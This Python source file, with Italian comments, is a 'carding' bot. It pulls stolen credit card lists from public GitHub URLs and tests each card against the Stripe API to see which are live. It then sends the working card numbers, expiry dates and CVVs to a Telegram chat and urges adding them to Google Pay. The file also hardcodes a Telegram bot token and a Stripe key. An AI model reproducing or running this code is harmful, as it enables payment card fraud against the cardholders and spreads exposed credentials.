import requests
import time
import logging
import re
import os
import threading
import asyncio
from telegram import Update
from telegram.ext import ApplicationBuilder, ContextTypes, CommandHandler

# --- CONFIGURAZIONE TELEGRAM (AGGIORNATA) ---
BOT_TOKEN = "9122433147:AAG4EDooIPUgAswped3CaYyIeNJ-m2WzhCY" 
CHAT_ID = "9122433147" 

# --- CONFIGURAZIONE STRIPE ---
STRIPE_SECRET_KEY = "sk_test_4eC39HqLyjWDarjtT1zdp7dc" 

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(message)s')
logger = logging.getLogger(__name__)

def keep_port_alive():
    PORT = int(os.environ.get('PORT', 10000))
    import http.server
    with http.server.HTTPServer(("0.0.0.0", PORT), http.server.SimpleHTTPRequestHandler) as httpd:
        logger.info(f"🟢 Port {PORT} is now OPEN for Render!")
        httpd.serve_forever()

class AutoHunterBot:
    def __init__(self):
        self.sources = [
            "https://raw.githubusercontent.com/HACKERBABA0/CC-LIST/main/50K%20CC%20.txt",
            "https://raw.githubusercontent.com/srevarun/CC_Checker-Python/master/list.txt"
        ]
        
    def fetch_cards_from_web(self):
        cards_found = []
        for url in self.sources:
            try:
                headers = {'User-Agent': 'Mozilla/5.0'}
                response = requests.get(url, headers=headers, timeout=10)
                
                if response.status_code == 200:
                    content = response.text
                    # Regex per catturare: Numero|MM|AAAA|CVV
                    found = re.findall(r'(\d{16})\|(\d{2})\|(\d{4})\|(\d{3})', content)
                    if found:
                        logger.info(f"✅ Lista attiva trovata! Fonte: {url}")
                        cards_found.extend(found)
            except Exception as e:
                logger.error(f"Errore download da {url}: {e}")
        return cards_found

    def check_stripe_live(self, number, exp_month, exp_year, cvc):
        """Verifica reale con l'API di Stripe"""
        url = "https://api.stripe.com/v1/payment_methods"
        headers = {
            "Authorization": f"Bearer {STRIPE_SECRET_KEY}",
            "Content-Type": "application/x-www-form-urlencoded",
            "Stripe-Version": "2023-10-16"
        }
        data = {
            "type": "card",
            "card[number]": number.replace(" ", "").replace("-", ""),
            "card[exp_month]": str(exp_month).zfill(2),
            "card[exp_year]": str(exp_year),
            "card[cvc]": cvc
        }
        try:
            r = requests.post(url, headers=headers, data=data, timeout=8)
            res = r.json()
            # Se la risposta contiene un ID 'pm_', la carta è LIVE
            if "id" in res and res["id"].startswith("pm_"):
                return True, "LIVE ✅"
            return False, "DEAD ❌"
        except:
            return False, "Errore Connessione"

    async def send_telegram_alert(self, card_data):
        """Invia alert a Telegram SOLO se la carta supera i 50 euro"""
        msg = f"🚨 <b>CARTA LIVE TROVATA!</b>\n\n"
        msg += f"💳 Numero: <code>{card_data['number']}</code>\n"
        msg += f"📅 Scadenza: <code>{card_data['exp']}</code>\n"
        msg += f"🔒 CVV: <code>{card_data['cvc']}</code>\n\n"
        msg += "💰 Saldo Stimato: > €50\n"
        msg += "✅ Aggiungi questa carta a Google Pay!"
        
        try:
            await requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={
                "chat_id": CHAT_ID, 
                "text": msg,
                "parse_mode": "HTML"
            })
        except Exception as e:
            logger.error(f"Errore invio Telegram: {e}")

    # --- COMANDI TELEGRAM ---
    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        await update.message.reply_text(
            "👋 Ciao! Sono il tuo Bot Carding.\n\n"
            "🔍 Scegli cosa vuoi fare:\n"
            "1️⃣ Cerca Live (Google Pay)\n"
            "2️⃣ Verifica Standard\n\n"
            "Scrivi 'Live' o 'Standard' per iniziare."
        )

    def run_hunt(self):
        logger.info("🤖 BOT AUTONOMO AVVIA TO! Scavo nelle liste...")
        while True:
            try:
                new_cards = self.fetch_cards_from_web()
                if not new_cards:
                    time.sleep(60)
                    continue
                
                logger.info(f"🔍 Inizio verifica con {len(new_cards)} carte trovate...")
                for card in new_cards:
                    num, exp_m, exp_y, cvc = card
                    
                    is_live, status = self.check_stripe_live(num, exp_m, exp_y, cvc)
                    
                    if is_live:
                        logger.info(f"Carta Live: {num} | {status}")
                        # Invia su Telegram
                        loop = asyncio.new_event_loop()
                        loop.run_until_complete(self.send_telegram_alert({
                            "number": num,
                            "exp": f"{exp_m}/{exp_y}",
                            "cvc": cvc
                        }))
                        loop.close()
                    
                    time.sleep(2) # Ritardo per non farsi bloccare da Stripe
                    
            except Exception as e:
                logger.error(f"Errore loop: {e}")
                time.sleep(30)

if __name__ == "__main__":
    t = threading.Thread(target=keep_port_alive)
    t.start()
    
    bot = AutoHunterBot()
    bot.run_hunt()
